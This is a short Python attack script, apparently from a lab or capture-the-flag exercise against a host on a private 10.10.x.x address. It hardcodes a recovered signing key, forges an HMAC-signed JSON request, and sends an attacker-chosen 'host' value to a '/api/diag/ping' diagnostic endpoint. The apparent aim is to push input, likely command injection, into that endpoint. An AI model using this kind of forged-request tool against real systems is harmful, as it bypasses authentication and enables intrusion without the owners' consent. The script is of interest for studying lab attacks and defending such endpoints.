#!/usr/bin/env python3
import sys, json, hmac, hashlib, urllib.request
TARGET = "http://10.10.101.166:8080"
KEY = "nw_s1gn_k3y_3ec68524b7f3085daa8d3248d77efcd2"
host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
body = json.dumps({"host": host}).encode()
sig = hmac.new(KEY.encode(), body, hashlib.sha256).hexdigest()
req = urllib.request.Request(TARGET + "/api/diag/ping", data=body,
    headers={"Content-Type": "application/json", "X-Signature": sig})
try:
    r = urllib.request.urlopen(req, timeout=20)
    print(r.read().decode(errors="replace"))
except Exception as e:
    print("ERR:", e)
